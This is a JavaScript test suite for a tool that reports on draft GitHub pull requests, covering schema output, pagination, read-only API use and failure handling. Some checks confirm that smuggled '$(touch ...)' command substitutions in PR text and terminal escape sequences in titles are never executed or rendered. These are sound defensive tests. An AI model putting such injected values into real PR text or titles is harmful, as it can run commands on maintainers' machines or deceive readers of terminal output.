  check('--json matches docs/drafts.schema.json', j && !validate(j, SCHEMA).length, validate(j ?? {}, SCHEMA).slice(0, 5).join('; '));
  check('the schema names every next action the code can give', SCHEMA.$defs.next.properties.action.enum.join('|') === 'ask the owner|close|waiting on|merge main|run checks|ready for review');
  check('suggest only: every gh call was a read, and origin\'s refs did not move', ghCalls(R).every((a) => (a[0] === 'api' && a[1] === 'graphql') || (a[0] === 'repo' && a[1] === 'view')) && originRefs() === refs0);
  check('paginate with no per-PR calls: one paginated query for the list', ghCalls(R).filter((a) => a.some((x) => x.includes('pullRequests('))).length === 1 && ghCalls(R).some((a) => a.includes('--paginate')) && ghCalls(R).length === 2, JSON.stringify(ghCalls(R).map((a) => a.slice(0, 3))));

  const e = by.get(18);
  check('PR text is data: malformed block lines are reported, the valid wait is kept', act(18) === 'waiting on' && e.next.pr === 7 && j.malformed.some((m) => m.pr === 18 && m.lines.some((l) => l.includes('$(touch'))));
  check('PR text is data: nothing in it was run', !fs.existsSync(path.join(R.host, 'PWNED')) && !fs.existsSync(path.join(R.host, 'PWNED2')) && !fs.existsSync(path.join(TOOL, 'PWNED')));

  const t = drafts(R, ['--repo', 'acme/widgets']);
  check('the table: every draft, its next action and the blockers', t.code === 0 && /#13 .*merge main/.test(t.out) && /blockers/.test(t.out) && /#7 +frees 3 \(\+1 unconfirmed\)/.test(t.out) && /stale wait on #50 \(merged\)/.test(t.out), t.out);
  check('a title with terminal escapes is printed escaped', !t.out.includes('\u001b') && !t.out.includes('‮') && t.out.includes('\\x1b[2J') && t.out.includes('\\u{202e}'), JSON.stringify(t.out.split('\n').find((l) => l.includes('#18'))));
  check('the table shows what a person would run, and GitHub\'s mergeable only where it disagrees', /a person would run: gh pr close 1 /.test(t.out) && /mergeable says CONFLICTING; merge-tree says clean/.test(t.out) && (t.out.match(/mergeable says/g) ?? []).length === 2);

  const inc = drafts(R, ['--repo', 'acme/widgets', '--json', '--include-ready']);
  check('--include-ready lists the ready PRs too', inc.json?.drafts.some((d) => d.number === 7 && d.isDraft === false) && inc.json.counts.listed === 17);
  const own = drafts(R, ['--repo', 'acme/widgets', '--json', '--owner', 'session-7']);
  check('--owner lists only that owner\'s drafts', own.json?.drafts.map((d) => d.number).join() === '6');
  const rv = drafts(R, ['--json']);
  check('without --repo it asks gh repo view once', rv.code === 0 && rv.json?.repo === 'acme/widgets' && ghCalls(R).filter((a) => a[0] === 'repo').length === 1);
}

// ── unknown is never fine ───────────────────────────────────────────────────
console.log('unknown');
{
  setState(R, { ...BASE_STATE, failPage: 1 });
  const fp = drafts(R, ['--repo', 'acme/widgets', '--json']);
  check('a failed page makes the report unknown (exit 2), not a partial list', fp.code === 2 && fp.json?.complete === false && fp.json.drafts.length === 0 && /502/.test(fp.json.unknown.join()), `${fp.code} ${fp.out.slice(0, 300)}`);
  check('...and the unknown report still matches the schema', fp.json && !validate(fp.json, SCHEMA).length, validate(fp.json ?? {}, SCHEMA).join('; '));
  const ft = drafts(R, ['--repo', 'acme/widgets']);
  check('...and the table says no list is printed', ft.code === 2 && /UNKNOWN/.test(ft.out) && /no list is printed/.test(ft.out) && !/#13/.test(ft.out), ft.out);

  setState(R, { ...BASE_STATE, errorsPage: 1 });
  const ep = drafts(R, ['--repo', 'acme/widgets', '--json']);
  check('a page with errors makes the report unknown', ep.code === 2 && ep.json?.drafts.length === 0 && /errors/.test(ep.json.unknown.join()), `${ep.code} ${JSON.stringify(ep.json?.unknown)}`);

  setState(R, { ...BASE_STATE, sleep: 4 });
  const to = drafts(R, ['--repo', 'acme/widgets', '--json'], { config: { drafts: { fetchTimeoutS: 1 } } });
  check('a timed-out query is unknown', to.code === 2 && /timed out after 1 s/.test(to.json?.unknown.join()), `${to.code} ${JSON.stringify(to.json?.unknown)}`);

  setState(R, { ...BASE_STATE, prs: PRS.map((p) => (p.number === 4 ? { ...p, rollupOn: 'unreadable' } : p)) });
  const ur = drafts(R, ['--repo', 'acme/widgets', '--json']);
  const d4 = ur.json?.drafts.find((d) => d.number === 4);
  check('an unreadable rollup makes the draft ask the owner and the report exit 2', ur.code === 2 && d4?.next.action === 'ask the owner' && /unknown: checks/.test(d4.next.detail) && ur.json.drafts.length === 15, `${ur.code} ${JSON.stringify(d4?.next)}`);

  setState(R, { ...BASE_STATE, failResolve: true });
  const rs = drafts(R, ['--repo', 'acme/widgets', '--json']);
  check('a failed lookup of non-open waits is unknown for the drafts that wait on them', rs.code === 2 && rs.json?.drafts.find((d) => d.number === 11)?.next.action === 'ask the owner', `${rs.code} ${JSON.stringify(rs.json?.unknown)}`);

  setState(R, BASE_STATE);
  const gf = drafts(R, ['--repo', 'acme/widgets', '--json'], { config: { drafts: { remote: 'nosuch' } } });
  check('a failed git fetch makes merges and containment unknown', gf.code === 2 && gf.json?.drafts.every((d) => d.merge.state === 'unknown') && /git fetch/.test(gf.json.unknown.join()), `${gf.code} ${JSON.stringify(gf.json?.unknown?.slice(0, 2))}`);
}

// ── over 200 PRs ────────────────────────────────────────────────────────────
console.log('over 200 PRs');
{
  setState(B, { repo: 'acme/many', prs: B_PRS });
  const r = drafts(B, ['--repo', 'acme/many', '--json']);
  check('over 200 PRs: every one is listed, from one paginated call', r.code === 0 && r.json?.counts.open === 230 && r.json.drafts.length === 230 && r.json.pages === 3, `${r.code} ${r.json?.counts?.open} ${r.json?.pages} ${r.err.slice(0, 300)}`);
  const calls = ghCalls(B);
  check('over 200 PRs: no per-PR API call', calls.length === 1 && calls[0].includes('--paginate'), JSON.stringify(calls.map((a) => a.slice(0, 3))));
  check('over 200 PRs: identical heads are duplicates of the oldest, never of each other', r.json?.drafts.filter((d) => d.next.action === 'close').length === 230 - 23
    && r.json.drafts.filter((d) => d.next.action === 'close').every((d) => d.next.pr === ((d.number % 23) || 23)));
}

function ACTIONS_IDX(a) { return ['ask the owner', 'close', 'waiting on', 'merge main', 'run checks', 'ready for review'].indexOf(a); }

if (!process.env.KEEP) fs.rmSync(tmp, { recursive: true, force: true });
console.log(fail ? `\n== drafts tests: ${fail} FAILED, ${pass} passed ==` : `\n== drafts tests: ${pass} passed ==`);
process.exit(fail ? 1 : 0);
